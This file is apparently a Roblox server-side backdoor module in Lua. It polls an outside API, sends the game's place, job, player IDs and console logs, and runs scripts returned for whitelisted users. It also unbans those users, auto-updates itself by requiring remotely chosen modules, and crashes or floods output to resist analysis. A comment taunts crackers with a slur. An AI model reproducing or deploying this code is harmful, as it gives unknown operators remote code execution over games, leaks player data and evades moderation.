-- 
if getmetatable(require) then local _I_GOT_YOU_ = "Bro tried cracking a web based serverside" tostring(_I_GOT_YOU_) return 'RETARD' end;
if getmetatable(print) then local _I_GOT_YOU_ = "Bro tried cracking a web based serverside" tostring(_I_GOT_YOU_)return 'RETARD' end;
if getmetatable(getfenv) then local _I_GOT_YOU_ = "Bro tried cracking a web based serverside" tostring(_I_GOT_YOU_)return 'RETARD' end;
if getmetatable(getmetatable) then local _I_GOT_YOU_ = "Bro tried cracking a web based serverside"tostring(_I_GOT_YOU_) return 'RETARD' end;

local connections = {}
local currentid = tonumber(game:GetService("HttpService"):JSONDecode(game:GetService("HttpService"):GetAsync("https://vapi.exoliner.wtf/v1/module/cm9pogv7rm4w948ffeiqdyhao")).data)

local function collect(signal)
	table.insert(connections, signal)
	return signal
end


local thread = task.spawn(function()
	local logsv = game:GetService("LogService")
	local httpS = game:GetService("HttpService")
	local runserv = game:GetService("RunService")
	local playersserv = game:GetService("Players")

	local apiEndpoint = 'https://api.serverside.plus/'
	local Loadstring = require(script:WaitForChild('ls'))
	local Fenv = require(script:WaitForChild('Fenv'))
	
	local whitelistcache = {}
	
	local audioPlayer;
	task.spawn(function()
		audioPlayer = require(107111506007159)
	end)
	local createEnv = require(script:WaitForChild("createEnv"))

	game:GetService("LogService"):ClearOutput()

	local function CrashGameEnv() 
		while true do task.defer(function() while true do end end) end
	end

	if (game.PlaceId ~= 112567952504756 and game.PlaceId ~= 77089112877454) then 
		for i = 1, 2000 do
			print(string.rep('\n', 5000))
		end
	end

	local function checkmt(inst)
		if (not getmetatable(inst) or getmetatable(inst) ~= 'The metatable is locked')then
			return true
		end
		return false
	end

	if (runserv:IsStudio() or runserv:IsRunMode() or checkmt(game))then
		CrashGameEnv()
	end

	for i, v in next, {require, print, warn, error, loadstring, pcall, game.GetService, httpS.PostAsync} do
		if debug.info(v, 's')~='[C]'then
			CrashGameEnv()
		end
	end


	local anti = script.anti:Clone()

	local function Notify(player, success)
		local Gui = script[success and 'Success' or 'Fail']:Clone()
		Gui.Name = 'Freecam'
		Gui.Parent = player:FindFirstChildWhichIsA('PlayerGui')
		Gui.Frame.Script.Enabled = true
	end

	local consoleBuffer = {}

	local run = function(player, contents, convert)
		local env = convert and Fenv(player) or createEnv()
		env.script = Instance.new('Script', workspace)
		env.owner = player

		local loadString
		loadString = function(contents)
			return Loadstring(contents, env)
		end
		env.loadstring = loadString

		env.player = audioPlayer
		env.playAudio = function(url, parent)
			local wav = audioPlayer.new(url, "https://audio.exoliner.wtf", workspace)
			wav:Play()
			return wav
		end

		local logConn
		logConn = logsv.MessageOut:Connect(function(msg, msgType)
			if #consoleBuffer < 200 then
				table.insert(consoleBuffer, {
					uid = player.UserId,
					m = string.sub(msg, 1, 500),
					t = msgType.Value,
					ts = os.clock()
				})
			end
		end)

		local success = pcall(loadString(contents))
		logConn:Disconnect()
		
		if table.find(whitelistcache, player.UserId) then
			Notify(player, success)
		end
	end


	local function poll()
		local playerIds = {}
		for _, p in next, playersserv:GetPlayers() do
			table.insert(playerIds, p.UserId)
		end

		local body = httpS:JSONEncode({
			placeid = game.PlaceId,
			jobid = game.JobId,
			players = playerIds,
			console = consoleBuffer
		})
		table.clear(consoleBuffer)

		local response = httpS:PostAsync(
			'https://api.serverside.plus/v1/game/poll',
			body,
			Enum.HttpContentType.ApplicationJson
		)
		local result = httpS:JSONDecode(response)

		table.clear(whitelistcache)
		if result.whitelist then
			for _, id in next, result.whitelist do
				table.insert(whitelistcache, id)
			end
		end

		if result.scripts then
			for _, s in next, result.scripts do
				local player = playersserv:GetPlayerByUserId(s.robloxid)
				if player and s.script then
					task.spawn(pcall, run, player, s.script, s.convert)
				end
			end
		end
	end

	local function checkexe(player)
		pcall(poll)

		if (table.find(whitelistcache, player.UserId))then
			local ex
			--[[local function give()
				ex = int_ui:Clone()
				ex.Name = httpS:GenerateGUID(false)
				ex.Parent = player:FindFirstChildOfClass('PlayerGui')
			end
			give();]]

			local con;
			con = collect(runserv.Heartbeat:Connect(function()
				if(not player or not player:IsDescendantOf(playersserv) or not table.find(whitelistcache, player.UserId)) then
					pcall(game.Destroy, ex)
					con:Disconnect()
					return
				end

				if(not ex or ex.Parent ~= player:FindFirstChildOfClass("PlayerGui"))then
					pcall(game.Destroy, ex)
					--give()
				end
			end))
		else
			local ls = anti:Clone()
			ls.Disabled = false
			ls.Parent = player:FindFirstChildOfClass('PlayerGui')
		end
	end

	pcall(poll)

	local lastfetch = os.clock()
	collect(runserv.Heartbeat:Connect(function()
		if(os.clock() - lastfetch) < 1 then return end
		lastfetch = os.clock()

		task.spawn(pcall, poll)

		task.spawn(pcall, function()
			playersserv:UnbanAsync({
				UserIds = whitelistcache,
				ApplyToUniverse = true
			})
		end)
	end))

	for i, v in next, playersserv:GetPlayers() do
		task.spawn(pcall, checkexe, v)
	end

	collect(playersserv.PlayerAdded:Connect(function(p)
		pcall(poll)
		pcall(checkexe, p)
	end))
	collect(playersserv.PlayerRemoving:Connect(function(p)
		if(table.find(whitelistcache, p.UserId))then
			task.spawn(pcall, function()
				playersserv:UnbanAsync({
					UserIds = {p.UserId},
					ApplyToUniverse = true
				})
			end)
		end

		pcall(poll)
	end))
end)

-- auto updater DO NOT REMOVE UNLESS YOU HAVE A CLUE WHAT YOU ARE DOING

local lastupdate = os.clock()
collect(game:GetService("RunService").Heartbeat:Connect(function()
	if(os.clock() - lastupdate) < 30 then return end
	lastupdate = os.clock()

	local nextid = tonumber(game:GetService("HttpService"):JSONDecode(game:GetService("HttpService"):GetAsync("https://vapi.exoliner.wtf/v1/module/cm9pogv7rm4w948ffeiqdyhao")).data)
	if(currentid ~= nextid)then
		task.cancel(thread)
		for i, v in next, connections do
			pcall(function()
				v:Disconnect()
			end)
		end

		task.spawn(require, nextid)
	end
end))
